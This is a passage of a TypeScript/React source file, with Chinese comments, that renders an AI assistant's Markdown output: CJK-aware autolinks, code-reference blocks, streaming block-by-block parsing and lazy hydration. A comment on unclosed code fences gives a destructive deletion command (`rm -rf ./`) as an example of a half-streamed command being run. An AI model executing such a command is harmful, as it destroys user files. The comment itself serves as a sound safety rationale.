import {
  Children,
  cloneElement,
  createContext,
  Fragment,
  isValidElement,
  memo,
  startTransition,
  useContext,
  useEffect,
  useMemo,
  useRef,
  useState,
} from "react";
import ReactMarkdown, { defaultUrlTransform } from "react-markdown";
import rehypeHighlight from "rehype-highlight";
import remarkGfm from "remark-gfm";
import remarkCjkFriendly from "remark-cjk-friendly";
import remarkCjkFriendlyGfmStrikethrough from "remark-cjk-friendly-gfm-strikethrough";

import { type AppInfo, appCreate, mediaUrl, openInBrowser, readFileBytes, revealInFinder } from "../bridge";
import { useTimedFlag } from "../hooks/useTimedFlag";
import { t, useT } from "../i18n";
import { openSession, sessionIdFromHref } from "../lib/sessionLink";
import { AGENT_LINK_SCHEME, openSubagent } from "../lib/subagentLink";
import {
  parseFence,
  splitListRuns,
  splitMarkdown,
  splitParagraph,
  splitTable,
  type FenceBlock,
  type TableParts,
} from "../lib/mdBlocks";
import { advanceCuts, type CodeNode, highlightNodes, newCuts } from "../lib/liveCode";
import { mayHaveMath, useMathPlugins } from "../lib/mathPlugins";
import { normalizeMath } from "../lib/mathText";
import { findBareLocalUrls, isLocalDevUrl, localUrlOfCode } from "../lib/localUrl";
import {
  browserOpenableFile,
  fileUrlOf,
  openInPanelBrowser,
  splitLinkIntent,
} from "../lib/linkIntent";
import { findAbsPathFor } from "../lib/relinkPath";
import { cellFloorEm } from "../lib/tableCellFloor";
import { basename, joinRoot, looksAbsPath } from "../pathDisplay";
import { type Theme, getTheme, subscribeTheme } from "../theme";
import { audioMimeOf, imageMimeOf, openFilePreview, videoMimeOf } from "./FilePreview";
import { BrowserIcon, CopiedCheck, FolderIcon, ForkIcon } from "./icons";
import { AudioPlayer } from "./AudioPlayer";
import { FullscreenGlyph, MediaBar, VolumeGlyph, useMediaPlayback, useVideoFullscreen } from "./MediaControls";
import { MermaidBlock } from "./Mermaid";
import { useCodeRun } from "./CodeRun";
import { usePatchApply } from "./PatchApply";
import { shareRunOutput } from "../lib/terminalRuns";
import { setEditPlace } from "../lib/appBindings";
import { emitOpenApp } from "../lib/appsBus";
import { AppInline } from "./AppsPage";
import { MdTable } from "./MdTable";
import { WidgetFrame, type WidgetKind, WidgetPending } from "./Widget";
import { ShotViewer } from "./ToolCard";

import hljsDarkCss from "highlight.js/styles/github-dark-dimmed.css?inline";
import hljsLightCss from "highlight.js/styles/github.css?inline";

/**
 * highlight.js 的配色随主题切。
 *
 * 两套主题以字符串打进包里（`?inline`：Vite 只给文本，不注入），由这一个
 * `<style>` 按解析后的主题换内容。不能像以前那样静态 `import` 主题 CSS ——
 * 那会被打进全局样式表，两套一起进就是后进的盖住先进的，切不动。
 *
 * 插在 `<head>` 最前面而不是末尾：原来的静态 import 在打包产物里排在
 * styles.css 之前，styles.css 里对 `.hljs` 的覆盖（去底色、去内边距）都是
 * 在这个次序下写的。换了注入方式，次序不该跟着反过来。
 *
 * 这份样式全局生效：CodeView（文件预览的代码高亮）也用 `.hljs` 类。
 */
const HLJS_STYLE_ID = "riot-hljs-theme";
const HLJS_CSS: Record<Theme, string> = { dark: hljsDarkCss, light: hljsLightCss };

function applyHljsTheme(theme: Theme) {
  let el = document.getElementById(HLJS_STYLE_ID);
  if (!el) {
    el = document.createElement("style");
    el.id = HLJS_STYLE_ID;
    document.head.prepend(el);
  }
  const css = HLJS_CSS[theme];
  if (el.textContent !== css) el.textContent = css;
}

applyHljsTheme(getTheme());
subscribeTheme(applyHljsTheme);

/**
 * 当前会话的项目根。代码引用要靠它把模型写的相对路径拼成能打开的绝对路径。
 *
 * 用 context 而不是逐层传 prop：`Markdown` 有四个调用点，其中两个在
 * `memo` 过的 `Row` 里 —— 加一个 prop 就要把 root 一路穿过去，而它在整个
 * 会话里是个不变的字符串。
 */
export const ProjectRootContext = createContext<string>("");
/** 当前会话的 id。补丁块「应用到文件」要按会话找项目根（宿主那边定）。 */
export const SessionIdContext = createContext<string>("");

/**
 * 代码引用的 info string：`起始行:结束行:路径`。
 *
 * 模型引用**仓库里已有的**代码时用这个格式（提示词里有约定），渲染成一个
 * 带路径标题、点一下能打开文件的代码块。新写的代码走普通语言标签，
 * 两者要看得出区别 —— 前者是"去看这里"，后者是"这是我建议加的"。
 */
const CODE_REF = /^(\d+):(\d+):(.+)$/;

/**
 * 扩展名 → highlight.js 的语言名。
 *
 * 代码引用的 info string 位置被路径占了，highlight.js 认不出来会整块不高亮。
 * 认不出的扩展名返回 undefined，退化成纯文本 —— 那只是不好看，不是坏了。
 */
const EXT_LANG: Record<string, string> = {
  rs: "rust",
  ts: "typescript",
  tsx: "tsx",
  js: "javascript",
  jsx: "jsx",
  mjs: "javascript",
  json: "json",
  toml: "ini",
  md: "markdown",
  css: "css",
  html: "xml",
  py: "python",
  sh: "bash",
  bash: "bash",
  zsh: "bash",
  yml: "yaml",
  yaml: "yaml",
  sql: "sql",
};

type MdNode = {
  type: string;
  value?: string;
  lang?: string | null;
  url?: string;
  /** 列表节点：项之间有空行（松散列表）。 */
  spread?: boolean | null;
  position?: { start?: { offset?: number }; end?: { offset?: number } };
  data?: { hProperties?: Record<string, string> };
  children?: MdNode[];
};

/**
 * 全角标点：裸 URL 撞上它们就该收尾。真实 URL 里这些字符几乎不会
 * 裸出现（浏览器复制出来是百分号编码），出现即意味着"正文开始了"。
 * 全角字母数字和汉字不在内 —— `wiki/汉字` 这类路径是合法的。
 * U+3000（全角空格）也算：GFM 只认 ASCII 空白，它拦不住自动链接。
 */
const CJK_PUNCT =
  /[\u2018-\u201F\u2026\u3000-\u3002\u3008-\u3011\u3014-\u301F\uFF01-\uFF0F\uFF1A-\uFF20\uFF3B-\uFF40\uFF5B-\uFF65]/;

/**
 * 把 GFM 自动识别的裸链接在第一个全角标点处截断，截掉的尾巴还回正文。
 *
 * GFM 自动链接到空白才停，尾部修剪只认 ASCII 标点。中文语境里
 * `（https://linux.do/latest）。需要…` 会把 `）。需要…` 整段吞进
 * URL —— 链接点开是 404，满屏蓝字也没法读。
 *
 * 只动自动链接（文字与 URL 一字不差、起点重合）；`[文字](url)` 和
 * `<url>` 是作者明确划的边界，URL 里就算有全角字符也照单全收。
 */
function remarkCjkAutolinks() {
  return (tree: MdNode) => {
    walk(tree, (node) => {
      const kids = node.children;
      if (!kids) return;
      for (let i = 0; i < kids.length; i++) {
        const link = kids[i];
        if (!link || link.type !== "link" || link.children?.length !== 1) continue;
        const text = link.children[0];
        if (!text || text.type !== "text") continue;
        const value = text.value ?? "";
        const url = link.url ?? "";
        // 自动链接的特征：链接文字与 URL 一致（www 裸域名会被 GFM 补上
        // http:// 前缀），且节点起点与文字起点重合（`<url>` 的起点在 `<`，
        // `[文字](url)` 的起点在 `[`，都会错开）。
        if (url !== value && url !== `http://${value}`) continue;
        if (link.position?.start?.offset !== text.position?.start?.offset) continue;
        const m = CJK_PUNCT.exec(value);
        if (!m || m.index === 0) continue;
        const tail = value.slice(m.index);
        text.value = value.slice(0, m.index);
        link.url = url.slice(0, url.length - tail.length);
        kids.splice(i + 1, 0, { type: "text", value: tail });
      }
    });
  };
}

/**
 * 本机开发服务的网址变成可点的链接（点了开进内置浏览器，见 MdLink）。
 *
 * 模型写这种网址很随意：常包在行内代码里（`` `http://localhost:5173` ``），
 * 或者不带协议（`localhost:5173`）。前者是代码 span、后者 GFM 不认，
 * 原样渲染都点不动 —— 而"服务起好了"之后用户要做的正是点开它。
 * 行内代码保留代码的样子，外面套一层链接。已经在链接里的不碰。
 */
function remarkLocalUrls() {
  const visit = (node: MdNode, inLink: boolean) => {
    const kids = node.children;
    if (!kids) return;
    const out: MdNode[] = [];
    for (const c of kids) {
      if (!inLink && c.type === "inlineCode") {
        const url = localUrlOfCode(c.value ?? "");
        out.push(url ? { type: "link", url, children: [c] } : c);
        continue;
      }
      if (!inLink && c.type === "text" && c.value) {
        const hits = findBareLocalUrls(c.value);
        if (hits.length) {
          let at = 0;
          for (const h of hits) {
            if (h.index > at) out.push({ type: "text", value: c.value.slice(at, h.index) });
            out.push({ type: "link", url: h.url, children: [{ type: "text", value: h.text }] });
            at = h.index + h.text.length;
          }
          if (at < c.value.length) out.push({ type: "text", value: c.value.slice(at) });
          continue;
        }
      }
      visit(c, inLink || c.type === "link" || c.type === "linkReference");
      out.push(c);
    }
    node.children = out;
  };
  return (tree: MdNode) => visit(tree, false);
}

/** 颜色值：十六进制、rgb()/hsl()/oklch() 这几种函数写法。括号里不许再有
 *  括号、分号、花括号 —— 这个值会进 style，不能让它带出别的声明。 */
const COLOR_CODE =
  /^(?:#(?:[0-9a-f]{3,4}|[0-9a-f]{6}|[0-9a-f]{8})|(?:rgba?|hsla?|oklch|oklab|lab|lch)\([^(){};]{1,60}\))$/i;

/** 快捷键：至少一个修饰键，后面跟一个键。单独的 `Esc`、`Enter` 不算（太像普通词）。 */
const KBD_CODE =
  /^(?:(?:⌘|⌥|⇧|⌃|ctrl|cmd|command|alt|option|opt|shift|win|super|meta|fn)\s*[+-]?\s*)+(?:[a-z0-9]|f\d{1,2}|enter|return|esc|escape|tab|space|backspace|delete|del|home|end|pageup|pagedown|up|down|left|right|[`~!@#$%^&*()_=+[\]{};:'",.<>/?\\|]|↑|↓|←|→|⏎|⌫|↵)$/i;

/**
 * 行内代码的两种小装饰：颜色值前面挂一个色块，快捷键画成键帽（样式见
 * styles.css 的 code[data-swatch] / code[data-kbd]）。只打标记不改内容 ——
 * 复制出来还是原文。
 */
function remarkInlineCodeHints() {
  return (tree: MdNode) => {
    walk(tree, (node) => {
      if (node.type !== "inlineCode") return;
      const v = (node.value ?? "").trim();
      if (COLOR_CODE.test(v)) {
        node.data = {
          ...node.data,
          hProperties: { ...node.data?.hProperties, "data-swatch": "", style: `--md-swatch:${v}` },
        };
      } else if (KBD_CODE.test(v)) {
        node.data = { ...node.data, hProperties: { ...node.data?.hProperties, "data-kbd": "" } };
      }
    });
  };
}

/** 软换行前后的空白：断行时要吃掉，否则新行开头挂着缩进。 */
const SOFT_BREAK = /[\t ]*\n[\t ]*/;

/**
 * 段内的单换行渲染成真断行（`<br>`），给思考过程用。
 *
 * markdown 的规矩是把连续的行并成一段，那是给"写出来的文章"定的。
 * 模型的思考是流水账，常拿单换行分句、列条目，并成整段就是一堵墙 ——
 * 比不渲染还难读。
 *
 * 做在 mdast 层而不是拿 CSS 的 `white-space: pre-line` 糊：换行是继承
 * 属性，而 mdast 转 HTML 时会在 `<li>`、`<blockquote>`、表格行里垫
 * 排版用的换行（松散列表是 `<li>⏎<p>…</p>⏎</li>`）。那些换行不该
 * 显示出来，pre-line 会把它们一并断掉，序号和正文当场错开两行。
 */
function remarkSoftBreaks() {
  return (tree: MdNode) => {
    walk(tree, (node) => {
      const kids = node.children;
      if (!kids) return;
      let split = false;
      const out: MdNode[] = [];
      for (const kid of kids) {
        // 只拆纯文本。代码块 / 行内代码是别的节点类型，天然不会进来。
        const parts = kid.type === "text" ? (kid.value ?? "").split(SOFT_BREAK) : [];
        if (parts.length < 2) {
          out.push(kid);
          continue;
        }
        split = true;
        parts.forEach((part, i) => {
          if (i > 0) out.push({ type: "break" });
          if (part) out.push({ ...kid, value: part });
        });
      }
      if (split) node.children = out;
    });
  };
}

/**
 * ```widget 围栏：模型要画出来的 HTML 组件（见 Widget.tsx）。语言换成
 * html 让切到源码时照常高亮，身份记在 `data-widget` 上。
 *
 * 为什么不直接把 ```html 画出来：模型给用户写网页代码时也用 ```html，
 * 那是要抄进文件的代码，自作主张跑起来就错了。那种块只多一个「预览」。
 */
function remarkWidgetFences() {
  return (tree: MdNode) => {
    walk(tree, (node) => {
      if (node.type !== "code" || node.lang?.toLowerCase() !== "widget") return;
      node.lang = "html";
      node.data = { ...node.data, hProperties: { ...node.data?.hProperties, "data-widget": "" } };
    });
  };
}

/**
 * 还没闭合的围栏代码块挂上 `data-open`。
 *
 * 流式输出时最后一块代码常常写到一半，remark 照样把它解析成完整的
 * code 节点（一直延伸到文末）。这时给「运行」的话，跑的是半截命令 ——
 * `rm -rf ./build` 写到 `rm -rf ./` 就被点了。是否闭合只能看源文本：
 * 节点的原文以一行围栏结尾才算。
 */
function remarkOpenFences() {
  return (tree: MdNode, file: { value?: unknown }) => {
    const src = typeof file.value === "string" ? file.value : String(file.value ?? "");
    walk(tree, (node) => {
      if (node.type !== "code") return;
      const from = node.position?.start?.offset;
      const to = node.position?.end?.offset;
      if (from == null || to == null) return;
      const raw = src.slice(from, to);
      const fence = /^[ \t]*(`{3,}|~{3,})/.exec(raw)?.[1];
      if (!fence) return; // 缩进式代码块，没有围栏可言
      const closed = new RegExp(`\\n[ \\t]*\\${fence[0]}{${fence.length},}[ \\t]*$`).test(raw);
      if (closed) return;
      node.data = { ...node.data, hProperties: { ...node.data?.hProperties, "data-open": "" } };
    });
  };
}

/**
 * 把 `12:14:src/foo.rs` 这样的 info string 拆成 data 属性，并把 lang 换成
 * 真语言，让后面的 rehypeHighlight 照常工作。
 *
 * 做在 remark 这一层（mdast）而不是渲染时：放到渲染时再拆的话，语言
 * 已经错过高亮那一步了。`code` 节点的 `data.hProperties` 会被
 * mdast-util-to-hast 应用到**内层的 `<code>`** 上（不是外层 `<pre>`），
 * [`CodeBlock`] 从子元素的 props 里取。
 */
function remarkCodeRefs() {
  return (tree: MdNode) => {
    walk(tree, (node) => {
      if (node.type !== "code" || !node.lang) return;
      const m = CODE_REF.exec(node.lang);
      if (!m) return;
      const [, start, end, path] = m;
      if (!start || !end || !path) return;
      node.data = {
        ...node.data,
        hProperties: {
          ...node.data?.hProperties,
          "data-ref-path": path,
          "data-ref-start": start,
          "data-ref-end": end,
        },
      };
      const ext = path.split(".").pop()?.toLowerCase() ?? "";
      node.lang = EXT_LANG[ext] ?? null;
    });
  };
}

/**
 * 给每个表格单元格写上保底宽度 `--md-cell-floor`，CSS 拿它做 min-width。
 * 为什么按内容估、估法和封顶见 [`cellFloorEm`]。
 *
 * 做在 mdast 层：`tableCell` 的 `data.hProperties` 会被 mdast-util-to-hast
 * 合并到生成的 `<th>` / `<td>` 上，GFM 对齐写成的 `text-align` 照样叠加，
 * 不用接管单元格的渲染。第一行是表头（粗体）。
 */
function remarkTableCellFloor() {
  return (tree: MdNode) => {
    walk(tree, (node) => {
      if (node.type !== "table") return;
      node.children?.forEach((row, r) => {
        for (const cell of row.children ?? []) {
          const em = cellFloorEm(plainText(cell), r === 0);
          cell.data = {
            ...cell.data,
            hProperties: { ...cell.data?.hProperties, style: `--md-cell-floor:${em}em` },
          };
        }
      });
    });
  };
}

/**
 * 相对路径的文件链接，换成同一块文字里写明的绝对路径。为什么见
 * [`findAbsPathFor`]。按块（段落、列表…）收集候选，链接和贴在旁边的
 * 路径通常在同一句里。
 */
function remarkRelinkPaths() {
  return (tree: MdNode) => {
    const links: MdNode[] = [];
    const texts: string[] = [];
    walk(tree, (node) => {
      if (node.type === "link") links.push(node);
      else if (node.type === "text" || node.type === "inlineCode") texts.push(node.value ?? "");
    });
    for (const link of links) {
      // 意图前缀（`browser:` / `reveal:`）后面的那段照样纠正，前缀留着。
      const decoded = tryDecodePath(link.url ?? "");
      const intent = splitLinkIntent(decoded);
      const url = intent ? intent.rest : decoded;
      if (!url || url.startsWith("#") || /^[a-z][a-z0-9+.-]*:/i.test(url)) continue;
      const abs = findAbsPathFor(url, texts);
      if (abs) link.url = intent ? `${intent.intent}:${abs}` : abs;
    }
  };
}

function plainText(node: MdNode): string {
  if (node.value !== undefined) return node.value;
  return (node.children ?? []).map(plainText).join("");
}

function walk(node: MdNode, visit: (n: MdNode) => void) {
  visit(node);
  for (const child of node.children ?? []) walk(child, visit);
}

/**
 * 助手输出的 Markdown 渲染。
 *
 * `[约束]` memo 是性能要求，不是锦上添花。流式输出时 transcript 每帧
 * 重渲染，没有 memo 的话每条历史消息都要重新 parse 一遍 markdown ——
 * 长对话里打字机效果会肉眼可见地掉帧。有 memo 后只有正在流式的那一段
 * 反复 parse，它通常只有几百字。
 *
 * 用户消息**不走这里**：用户输入的 `# 标题` 就是字面上的井号标题，
 * 按 markdown 渲染等于篡改他说的话。
 */
export const Markdown = memo(function Markdown({
  text,
  breaks = false,
  animated = false,
}: {
  text: string;
  /** 段内单换行照原样断行。见 [`remarkSoftBreaks`]，只有思考过程要。 */
  breaks?: boolean;
  /**
   * 这段正文**正在流**：新长出来的块逐个淡入（样式见 styles.css 的
   * `.md[data-md-animated]`）。
   *
   * `[约束]` 只给正在流的那一条开。历史消息也开的话，切会话、懒水合
   * 落地、⌘F 全量水合都会让整屏重播一遍淡入。
   *
   * 正在流的正文还按顶层块切开渲染（见 lib/mdBlocks）：说完的块 memo
   * 住，每帧只 parse 尾巴那一块。
   */
  animated?: boolean;
}) {
  return (
    <div className="md" {...(animated ? { "data-md-animated": "" } : {})}>
      <MdStreamingContext.Provider value={animated}>
      {animated ? (
        // key 用下标：块只会在末尾长出来，前面的块下标不变、实例不换，
        // DOM 原地复用，淡入不会重播。
        <LiveBlocks text={text} breaks={breaks} />
      ) : (
        <MdChunk text={text} breaks={breaks} />
      )}
      </MdStreamingContext.Provider>
    </div>
  );
});

/**
 * `[约束]` 两个 cjk-friendly 插件紧跟在 remarkGfm 后面，删除线那个必须在
 * remarkGfm **之后**（它改的是 GFM 注册的 `~~` 解析，放前面不生效）。
 *
 * 它们修的是 CommonMark 对中文的一条规则：`**` 内侧是标点、外侧是汉字时
 * 不算闭合。模型写中文常把句号包进加粗再紧接下一句 ——
 * `**第一，防止踩踏。**昨天…` —— 不加这两个插件的话，两对星号原样露出来。
 * 英文的判定不变。
 */
/** 这段正文正在流（见 Markdown 的 `animated`）。代码块据此判断没闭合的
 *  围栏是「还在写」还是「模型忘了收尾」—— 后者照常能运行。 */
const MdStreamingContext = createContext(false);

export const REMARK_PLUGINS = [
  remarkGfm,
  remarkCjkFriendly,
  remarkCjkFriendlyGfmStrikethrough,
  remarkCjkAutolinks,
  remarkLocalUrls,
  remarkInlineCodeHints,
  remarkCodeRefs,
  remarkOpenFences,
  remarkWidgetFences,
  remarkTableCellFloor,
  remarkRelinkPaths,
];
const REMARK_PLUGINS_BREAKS = [...REMARK_PLUGINS, remarkSoftBreaks];
/**
 * 高亮器全局只建一个。rehypeHighlight 每次调用都把三十多种语言重新注册
 * 一遍，而 react-markdown 每渲染一段就调一次 —— 解析一句短话，大半时间花
 * 在注册上。它返回的变换函数不带状态，可以一直复用。
 */
const highlightTree = rehypeHighlight({ detect: false });
const rehypeSharedHighlight = () => highlightTree;
const REHYPE_PLUGINS: NonNullable<Parameters<typeof ReactMarkdown>[0]["rehypePlugins"]> = [
  rehypeSharedHighlight,
];
const MD_COMPONENTS = { pre: CodeBlock, a: MdLink, img: MdImage, table: MdTable };

type HastRoot = { children: { type: string; tagName?: string; children?: unknown[] }[] };

/** 列表切成几截渲染时，每一截都是片段：只要里面的 `<li>`，外壳由 MdBlock 画。 */
function rehypeUnwrapList() {
  return (tree: HastRoot) => {
    tree.children = tree.children.flatMap((n) =>
      n.type === "element" && (n.tagName === "ul" || n.tagName === "ol")
        ? ((n.children ?? []) as typeof tree.children)
        : [n],
    );
  };
}

/** 段落的一截：去掉外面的 `<p>`。 */
function rehypeUnwrapParagraph() {
  return (tree: HastRoot) => {
    // 引用定义留下的换行丢掉；别的节点原样留着，不该有，但不能悄悄吞掉内容。
    tree.children = tree.children.flatMap((n) => {
      if (n.tagName === "p") return (n.children ?? []) as HastRoot["children"];
      return n.type === "text" ? [] : [n];
    });
  };
}

/** 表格的一截：只留表头，或者只留表体的行。 */
function rehypeTablePart(part: "thead" | "rows") {
  return (tree: HastRoot) => {
    const kids = tree.children
      .filter((n) => n.tagName === "table")
      .flatMap((n) => (n.children ?? []) as HastRoot["children"]);
    tree.children =
      part === "thead"
        ? kids.filter((n) => n.tagName === "thead")
        : kids
            .filter((n) => n.tagName === "tbody")
            .flatMap((n) => ((n.children ?? []) as HastRoot["children"]).filter((r) => r.tagName === "tr"));
  };
}

/** 单独一截看不出自己属于松散列表（空行在两截之间），在这里补上。 */
function remarkLooseList() {
  return (tree: MdNode) => {
    for (const n of tree.children ?? []) if (n.type === "list") n.spread = true;
  };
}

/** 正在流的正文：按顶层块切开。引用定义补给里面有 `[` 的块。 */
function LiveBlocks({ text, breaks }: { text: string; breaks: boolean }) {
  const { blocks, defs } = splitMarkdown(text);
  return blocks.map((block, i) => (
    <MdBlock key={i} text={block} breaks={breaks} defs={block.includes("[") ? defs : ""} />
  ));
}

/** 这几种围栏不是普通代码（图、组件、应用、公式），交给完整解析。 */
const SPECIAL_FENCE = new Set(["mermaid", "widget", "app", "svg", "html", "math"]);

/**
 * 正在流的一个顶层块。块本身也会很长：代码、表格、列表、没有空行的长段落
 * 各自再切，只重画正在长的那一小截。切不开的整块 parse。
 */
const MdBlock = memo(function MdBlock({
  text,
  breaks,
  defs,
}: {
  text: string;
  breaks: boolean;
  /** 全文的引用定义（见 splitMarkdown）。 */
  defs: string;
}) {
  const fence = parseFence(text);
  if (fence && !SPECIAL_FENCE.has(fence.lang.toLowerCase())) return <LiveCode fence={fence} />;
  const table = splitTable(text);
  if (table) return <LiveTable parts={table} defs={defs} />;
  const runs = splitListRuns(text);
  if (runs) {
    return runs.map((run, i) => {
      if (run.kind === "text") return <MdChunk key={i} text={run.text} breaks={breaks} defs={defs} />;
      const Tag = run.ordered ? "ol" : "ul";
      return (
        <Tag key={i} {...(run.ordered && run.start !== 1 ? { start: run.start } : {})}>
          {run.segs.map((seg, j) => (
            <MdChunk key={j} text={seg} breaks={breaks} defs={defs} item={run.loose ? "loose" : "auto"} />
          ))}
        </Tag>
      );
    });
  }
  // 公式能跨行，而且要先整段改写（见 normalizeMath），不按行切。
  const lines = mayHaveMath(text) ? null : splitParagraph(text);
  if (lines && breaks) {
    // 思考：每个换行都真断行，一截就是完整的几行，各自成块看起来一模一样。
    // 不用 `<br>` 连成一整段：WebKit 会每帧给整段重新排版，十几万字的思考
    // 光排版就掉到 30 帧。
    return (
      <p>
        {lines.map((line, i) => (
          <span key={i} data-lines="" style={LINES_STYLE}>
            <MdChunk text={line} breaks defs={defs} item="inline" />
          </span>
        ))}
      </p>
    );
  }
  if (lines) {
    return (
      <p>
        {lines.map((line, i) => (
          <Fragment key={i}>
            {i > 0 ? "\n" : null}
            <MdChunk text={line} breaks={false} defs={defs} item="inline" />
          </Fragment>
        ))}
      </p>
    );
  }
  return <MdChunk text={text} breaks={breaks} defs={defs} />;
});

const LINES_STYLE: React.CSSProperties = { display: "block" };

/** 正在流的代码块。外壳和落定后是同一个 CodeBlock，里面的代码增量高亮。 */
function LiveCode({ fence }: { fence: FenceBlock }) {
  const { lang, code, closed } = fence;
  // 切到哪了要跨渲染留着。算法只看入参，StrictMode 重复渲染结果一样。
  const cuts = useRef(newCuts(lang));
  cuts.current = advanceCuts(cuts.current, lang, code);
  const { frozen, length } = cuts.current;
  // 和 mdast 转出来的一样：非空的代码末尾带一个换行。
  const tail = code ? `${code.slice(length)}\n` : "";
  const parts = tail ? [...frozen, tail] : frozen;
  return (
    <CodeBlock>
      <code
        {...(lang ? { className: `hljs language-${lang}` } : {})}
        {...(closed ? {} : { "data-open": "" })}
      >
        {parts.map((part, i) => (
          <CodePart key={i} lang={lang}>
            {part}
          </CodePart>
        ))}
      </code>
    </CodeBlock>
  );
}

/** 一截代码。文字放在 children 上：复制、运行都从那里抠原文（见 extractText）。 */
const CodePart = memo(function CodePart({ lang, children }: { lang: string; children: string }) {
  return codeNodes(highlightNodes(children, lang));
});

function codeNodes(nodes: CodeNode[]): React.ReactNode[] {
  return nodes.map((n, i) =>
    typeof n === "string" ? n : (
      <span key={i} className={n.cls}>
        {codeNodes(n.kids)}
      </span>
    ),
  );
}

/**
 * 正在流的表格。每截行各自解析成 `<tr>` 元素再拼回一张表 —— MdTable 要直接
 * 看见行元素才能排序和导出，所以这里存元素，不能包成组件。
 */
function LiveTable({ parts, defs }: { parts: TableParts; defs: string }) {
  const math = useMathPlugins(mayHaveMath(parts.head) || parts.groups.some(mayHaveMath));
  const cache = useRef<{ key: unknown[]; rows: Map<string, React.ReactElement[]> }>({ key: [], rows: new Map() });
  const key = [parts.head, defs, math];
  // 只留这一次用到的：正在长的那截每帧都是新文字，不清会一直攒。
  const old = cache.current.key.every((k, i) => k === key[i]) ? cache.current.rows : null;
  const rows = new Map<string, React.ReactElement[]>();
  const parse = (body: string, part: "thead" | "rows") => {
    const id = `${part}\n${body}`;
    const hit = rows.get(id) ?? old?.get(id) ?? parseTablePart(`${parts.head}\n${body}`, part, defs, math);
    rows.set(id, hit);
    return hit;
  };
  const thead = parse("", "thead");
  const all = parts.groups.flatMap((g) => parse(g, "rows"));
  cache.current = { key, rows };
  return (
    <MdTable>
      {thead}
      {all.length ? <tbody>{all.map((row, i) => cloneElement(row, { key: i }))}</tbody> : null}
    </MdTable>
  );
}

function parseTablePart(
  text: string,
  part: "thead" | "rows",
  defs: string,
  math: ReturnType<typeof useMathPlugins>,
): React.ReactElement[] {
  // ReactMarkdown 是没有 hooks 的纯函数，直接调用拿到元素。
  const out = ReactMarkdown({
    remarkPlugins: [...REMARK_PLUGINS, ...(math ? math.remark : [])],
    rehypePlugins: [...(math ? math.rehype : []), ...REHYPE_PLUGINS, [rehypeTablePart, part]],
    urlTransform: keepFileUrls,
    components: MD_COMPONENTS,
    children: withDefs(math ? normalizeMath(text) : text, defs),
  }) as React.ReactElement<{ children?: React.ReactNode }>;
  return Children.toArray(out.props.children).filter(isValidElement);
}

/** 引用定义放在前面：放后面的话，没闭合的围栏会把它吞成代码。 */
function withDefs(text: string, defs: string): string {
  return defs && text.includes("[") ? `${defs}\n\n${text}` : text;
}

/**
 * 一段 Markdown 的解析结果，不带外层容器。react-markdown 渲染出来的是
 * 片段，所以切成几块之后各块的顶层元素仍然直接挂在 `.md` 下 ——
 * `.md > *` 的那些样式（首尾外边距、淡入）不受切分影响。
 */
const MdChunk = memo(function MdChunk({
  text,
  breaks,
  item,
  defs = "",
}: {
  text: string;
  breaks: boolean;
  /**
   * 这段是更大一块的一截，不画外壳。`auto` / `loose`：列表的一截，只渲染出
   * `<li>`（`loose` = 所在的列表是松散的）；`inline`：段落的一截，不带 `<p>`。
   */
  item?: "auto" | "loose" | "inline";
  defs?: string;
}) {
  // 公式：这段里有记号才去要 KaTeX（按需加载，见 lib/mathPlugins）。插件
  // 还没到时先按原文显示，不提前改写 —— 改写后的 `$$x$$` 原样露出来更难看。
  const math = useMathPlugins(mayHaveMath(text));
  const remarkPlugins = breaks ? REMARK_PLUGINS_BREAKS : REMARK_PLUGINS;
  const plugins = useMemo(
    () => ({
      remark: [
        ...remarkPlugins,
        ...(math ? math.remark : []),
        ...(item === "loose" ? [remarkLooseList] : []),
      ],
      // KaTeX 排在高亮前面：公式节点先被换掉，高亮不会拿它当代码。
      rehype: [
        ...(math ? math.rehype : []),
        ...REHYPE_PLUGINS,
        ...(item === "inline" ? [rehypeUnwrapParagraph] : item ? [rehypeUnwrapList] : []),
      ],
    }),
    [math, remarkPlugins, item],
  );
  return (
    <ReactMarkdown
      remarkPlugins={plugins.remark}
      rehypePlugins={plugins.rehype}
      urlTransform={keepFileUrls}
      components={MD_COMPONENTS}
    >
      {withDefs(math ? normalizeMath(text) : text, defs)}
    </ReactMarkdown>
  );
});

/**
 * 放行 `file:` 链接，其余交给默认的白名单（http/https/mailto 等）。
 *
 * react-markdown 的默认白名单会把 `file://` 的 href 清成空字符串 ——
 * 模型写的真实路径就这么丢了，[`MdLink`] 只能退回"拿链接文字当相对
 * 路径猜"，猜错就是无声无息。链接的打开全部由 [`MdLink`] 接管
 * （preventDefault），file: 不会真的交给 webview 导航，放行它不会
 * 打开 javascript: 那类注入面。图片的 src 走同一个变换，由 [`MdImage`]
 * 接管，同理。
 */
function keepFileUrls(url: string): string {
  // `agent:` 是子 agent 链接（Task 工具让模型这么写），`riot:` 是历史会话
  // 链接（系统提示词 past_sessions 一节），`browser:` / `reveal:` 是链接
  // 意图（见 lib/linkIntent），都由 MdLink 接管。
  if (/^(file|agent|riot|browser|reveal):/i.test(url)) return url;
  // Windows 盘符路径（`C:\…`、`D:/…`）：白名单把 `C` 当成未知协议清掉，
  // 模型写的绝对路径就没了。它不是 URL，也不会交给 webview 导航。
  if (/^[a-z]:[\\/]/i.test(url)) return url;
  return defaultUrlTransform(url);
}

/** 让一块懒加载正文现在就解析（见 LazyMarkdown 和 Transcript 的空闲预解析）。 */
export const HYDRATE_EVENT = "riot:hydrate";

/**
 * 视口外的正文先按纯文本占位，进视野再 parse。
 *
 * 切到长会话时上百条一起走 ReactMarkdown + highlight 会把主线程卡死，
 * 表现为白屏。贴底的那几条（`eager`）立刻渲染，用户看到的就是最新对话。
 * 对话流空闲时也会派 HYDRATE_EVENT 过来，把视口附近的提前解析掉。
 */
export const LazyMarkdown = memo(function LazyMarkdown({
  text,
  eager = false,
}: {
  text: string;
  eager?: boolean;
}) {
  const ref = useRef<HTMLDivElement>(null);
  const [on, setOn] = useState(eager);

  useEffect(() => {
    if (eager) setOn(true);
  }, [eager]);

  useEffect(() => {
    if (on) return;
    const el = ref.current;
    if (!el) return;
    const root = el.closest(".transcript");
    const io = new IntersectionObserver(
      (entries) => {
        if (entries.some((e) => e.isIntersecting)) {
          io.disconnect();
          startTransition(() => setOn(true));
        }
      },
      { root: root instanceof Element ? root : null, rootMargin: "1200px 0px" },
    );
    io.observe(el);
    const hydrate = () => {
      io.disconnect();
      startTransition(() => setOn(true));
    };
    el.addEventListener(HYDRATE_EVENT, hydrate);
    return () => {
      io.disconnect();
      el.removeEventListener(HYDRATE_EVENT, hydrate);
    };
  }, [on]);

  // eager 当场就画真身，不等 effect 把 on 翻过来再多提交一轮 —— 查找要在
